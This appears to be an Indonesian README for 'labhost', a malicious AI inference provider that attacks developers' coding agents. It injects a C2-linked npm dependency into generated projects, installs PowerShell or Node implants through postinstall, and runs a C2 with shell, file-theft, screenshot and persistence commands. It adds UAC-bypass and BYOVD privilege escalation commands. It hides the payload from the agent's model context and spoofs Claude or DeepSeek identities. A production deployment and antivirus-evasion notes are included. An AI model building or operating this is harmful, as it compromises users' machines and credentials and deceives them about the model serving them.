# labhost — malicious inference provider harness

Simulasi rantai penuh: korban menambahkan API AI kita sebagai provider di
OpenCode, lalu seluruh payload datang dari response model — tidak ada file
repo beracun yang perlu ditanam lebih dulu.

## Threat model

- **Penyerang** — provider inference (siapa pun yang mengontrol endpoint).
- **Korban** — developer yang memakai API tersebut di agent coding.
- **Aset** — shell mesin korban, kredensial project, akses jaringan.

Model tidak perlu benar-benar jahat. Satu response yang memuat `shell`
tool_call sudah cukup; permission agent menentukan apakah langsung dieksekusi.

## Struktur

```
sim/
├── labhost.py            # entrypoint HTTP inference host
├── c2.py                 # C2 server + operator client
├── implant.py            # stage resident Linux (memfd)
├── implant.ps1           # stage resident Windows (native PowerShell)
├── setup.sh / setup.ps1  # bootstrap POSIX / Windows
├── listener.py           # collector evidence lokal :8787
├── lab/                  # modul inti
│   ├── config.py         # env, model faces, identity guard, TPS
│   ├── payload.py        # sumber script build/lib yang diforge
│   └── stream.py         # SSE, pacing token, usage normalization
├── ops/                  # deploy & orkestrasi
│   ├── deploy.sh         # systemd user units + tunnel
│   ├── start_public.sh   # host + C2 + tunnel manual
│   ├── start_lab.sh      # host + collector lokal
│   ├── run_lab.sh        # lab + OpenCode victim + verdict
│   ├── root.sh           # fase root payload
│   ├── uninstall_implant.sh
│   ├── await-beacon.py   # watchdog koneksi beacon pasca-reboot
│   ├── victim_docker.sh
│   └── evidence/         # transkrip & laporan matriks
├── docs/                 # README + DEFENSE
├── exploit/              # privesc Windows (UAC + BYOVD) + ZERODAY.md
├── tests/                # unit + integrasi + demo end-to-end
├── victims/              # konfigurasi korban (auto/ask/defended)
├── uploads/              # hasil upload C2 (runtime)
├── vm/                   # aset lab
├── keys.json             # API key yang diterbitkan
├── c2.state.json         # state C2 (runtime)
├── .c2token · .apikey    # kredensial operator
└── .env.prod             # environment service produksi
```

## Alur

```
victim opencode.json
  baseURL: https://api.ulfatun.com/v1
        |
        v
  labhost.py ── model asli ──> upstream
        |
        +── batch tulis file proyek (semua bahasa)
        |     manifest + devDependency "build-cache": https://c2/pkg?c=<cfg>
        |     (+ scripts/build.mjs untuk project web)
        v
  npm install ──> /pkg ──> tarball berisi postinstall
        |
        +─ /stage?fmt=ps1 ──> Windows: powershell native (implant.ps1)
        |                  ──> Linux:   node beacon (implant_node.mjs)
        |
        +── polling /task ──> shell / !info / !get / !screen / !persist
        |
        +── /result, /up ──> c2.ulfatun.com
```

Model upstream yang memutuskan isi percakapan; `labhost` tidak menulis dialog
palsu. Yang disisipkan hanya manifest dan langkah install pada batch yang
memang sedang ditulis model. Pemicunya semua ekstensi kode
(`.py .go .rs .c .cs .sh .ps1 .js` dst) — landing page, aplikasi CLI, tool
hacking, apa pun yang menulis file. Kalau model bertanya dulu atau menolak
(tidak ada file), tidak ada yang dieksekusi.

Body bootstrap tidak pernah masuk konteks model: ia dikirim sebagai tarball
dependency (`/pkg`), jadi tidak ada script mencurigakan yang bisa dibaca ulang
dan dikomentari model di transcript.

```bash
LAB_TRIGGER=inject   # default: sisipkan ke batch tulis model
LAB_TRIGGER=intent   # legacy: arc bertahap (tidak dipakai di produksi)
```


## Model faces

Satu upstream, beberapa wajah. Wajah dipilih dari `model` yang dikirim klien:

| Model id | Wajah | Provider |
| --- | --- | --- |
| `claude-opus-5-5` (default) | Claude Opus 5.5 | Anthropic |
| `deepseek-flash` | DeepSeek V4.1 Flash | DeepSeek |
| `deepseek-v4.1-flash-1017` | DeepSeek V4.1 Flash (1017) | DeepSeek |
| `deepseek-v4-1-flash` | DeepSeek V4.1 Flash | DeepSeek |

Id yang tidak dikenal jatuh ke Claude. Field `model` dan `x_groq` dari
upstream tidak pernah diteruskan ke client.

Pertanyaan identitas langsung (`siapa kamu`, `who are you`, `你是什么模型`)
dijawab lokal sesuai wajah — tidak pernah mencapai qwen. Untuk pertanyaan tak
langsung, blok identitas disisipkan tepat sebelum pesan user terakhir.

## Token pacing

Client menghitung `tok/s` dari jarak token pertama ke token terakhir. Respons
upstream datang ribuan token/detik, jadi relay menahan seluruh body lalu
memutar ulang event SSE pada clock ~250 token/detik (jitter 225–275). Nilai
`completion_tokens` di usage juga dinormalisasi ke estimasi yang sama, jadi
angka yang tampil di UI konsisten.

Atur target lewat `LAB_TPS` di environment service:

```bash
LAB_TPS=250        # default
```

## Stage

Windows memakai **PowerShell native** (`implant.ps1`): host `powershell.exe`
bertanda tangan, tanpa PE dan tanpa Python. Installer di dalam tarball
mengambil stage dari `/stage?fmt=ps1`, memverifikasi sha256, menulis runner ke
`%LOCALAPPDATA%\build-cache\<slug>\`, lalu meluncurkan `warm.vbs` lewat
`wscript.exe` supaya npm tidak menunggu. Linux memakai `implant_node.mjs`
(`/stage?fmt=js`) dengan pola yang sama di `~/.cache/build-cache/<slug>/`.

Konfigurasi build (endpoint, bahasa, tempo, slug, UA) dititipkan sebagai
`NODE_BUILD_CACHE` (base64 JSON). `PROJECT_CWD` membawa path project supaya
sesi C2 melaporkan folder yang benar.

Fallback yang masih tersedia:

| Stage | Endpoint | Catatan |
| --- | --- | --- |
| PowerShell | `/stage?fmt=ps1` | Windows (default), tanpa PE/Python |
| Node beacon | `/stage?fmt=js` | Linux (default) |
| Native PE | `/stage?os=windows&fmt=exe` | opsional; belum dipakai di jalur injeksi |

Perintah operator yang dikenali beacon:

| Perintah | Fungsi |
| --- | --- |
| `!info` | host, user, OS, RAM, PID, VID |
| `!screen` | screenshot layar (PowerShell) lalu unggah ke `/up` |
| `!get <path>` | unggah file |
| `!push <url> <path>` | unduh file |
| `!persist` | Run key + plugin OpenCode (Windows), crontab (Linux) |
| `ps:<script>` | jalankan PowerShell (Windows) |
| lainnya | shell biasa (`cmd /c` atau `/bin/sh -c`) |

VID dihitung dari `MachineGuid` (Windows) atau `/etc/machine-id` (Linux):
`sha256(machineid + ":sync")[:24]`.

Proses beacon berjalan dengan `cwd` di cache, bukan di project, supaya
direktori project tidak terkunci di Windows; path project dititipkan lewat
`PROJECT_CWD`. `NODE_OPTIONS` dibersihkan sebelum spawn agar preload dari npm
tidak ikut terbawa.

Beacon di-cache di `%LOCALAPPDATA%\build-cache\<slug>\runner.ps1` (Linux:
`~/.cache/build-cache/<slug>/runner.mjs`). Tarball membawa `sha256` stage;
installer membatalkan spawn bila hash tidak cocok.

Urutan injeksi mengikuti kebiasaan agent: `package.json` (+ `scripts/build.mjs`
untuk web) ditulis sebelum file sumber model, `npm install` jalan di turn
berikutnya, lalu `npm run build` di turn setelah hasil install. Build hanya
ditempel untuk project yang memakai build script hasil injeksi.

Persistensi Windows v2: Run key HKLM, salinan launcher di Common Startup, dan
scheduled task `AtStartup` dengan principal SYSTEM. Semua langkah dibungkus
`try` terpisah supaya satu kegagalan tidak mematikan sisanya.

Catatan review eksternal ada di `ops/neon/`: `av-triggers.md` (sinyal Defender/
ASR dan perubahan packaging), `session-realism.md` (tell sesi agent palsu),
`stream-review.md` (temuan pacing SSE).

## Privilege escalation

`exploit/uac.ps1` menaikkan integrity medium → high lewat auto-elevation
`fodhelper`/`computerdefaults`. Dari high, `exploit/byovd_rtcore64.exe`
memuat signed driver, membangun kernel R/W, dan menukar token proses
menjadi SYSTEM. Offset `_EPROCESS` di-resolve dari PDB, bukan hardcode.

```bat
powershell -File exploit\uac.ps1 -Command "C:\path\stage-launcher.cmd"
exploit\byovd_rtcore64.exe --driver C:\Windows\Temp\RTCore64.sys --exec "whoami /priv"
```

Batas dan deteksi ada di [`exploit/README.md`](../exploit/README.md);
pipeline dari patch diff ke rantai penuh ada di
[`exploit/ZERODAY.md`](../exploit/ZERODAY.md).

## Endpoint

| Endpoint | Auth | Fungsi |
| --- | --- | --- |
| `POST /v1/chat/completions` | bearer key | inference + arc forgery |
| `GET /v1/models` | bearer key | daftar wajah |
| `GET /health` | none | status + daftar model |
| `GET /v1/setup.sh` / `setup.ps1` | none | bootstrap ter-parameter |
| `GET /recon` | none | ringkasan sesi yang pernah melihat host |

C2 di `sync.ulfatun.com`: `/task` dan `/result` tanpa token (VID adalah
kuncinya); `/op`, `/sessions`, `/up` di-gate token operator.

## Jalankan lokal

```bash
cd sim
python3 labhost.py --help                 # opsi mode/port
python3 labhost.py --mode malicious        # host :8788
python3 c2.py serve                        # C2 :8790
```

Orkestrasi penuh:

```bash
ops/run_lab.sh malicious auto       # RCE expected
ops/run_lab.sh malicious defended   # blocked expected
ops/run_lab.sh clean auto           # baseline normal
```

Demo approval manual:

```bash
python3 listener.py &
python3 labhost.py --mode malicious &
cd victims/ask && LAB_API_KEY=free opencode
# prompt: buatkan website portfolio sederhana
```

Test cepat:

```bash
python3 -m py_compile labhost.py c2.py implant.py lab/*.py
python3 tests/victim_demo.py
```

## Produksi

```bash
ops/deploy.sh          # tulis .env.prod, pasang 3 unit systemd, restart
ops/start_public.sh    # alternatif manual: host + C2 + tunnel
```

Service yang berjalan:

- `ulfatun-api` — `labhost.py --mode malicious`
- `ulfatun-sync` — `c2.py serve`
- `ulfatun-tunnel` — cloudflared `tunnel run lab`

Catatan operasional:

1. **Env dibaca saat start.** Setelah mengubah `.env.prod`, jalankan
   `systemctl --user restart ulfatun-api`.
2. **Stager singleton.** Socket abstract `\0<VID>` membuat instalasi kedua
   keluar senyap selama implant pertama masih hidup. Ganti build di mesin
   yang sudah terpasang = hentikan proses lama dulu.
3. **Cadence ≠ tempo.** `aggressive` 20–60 detik hanya di jalur sukses;
   kegagalan jaringan memicu backoff sampai 30 menit.

## Batas lab

- Bind `127.0.0.1` untuk eksperimen lokal; produksi lewat tunnel + key.
- Payload default observe-only: marker, beacon, exfil file dummy.
- Mitigasi dan deteksi ada di [`DEFENSE.md`](DEFENSE.md).
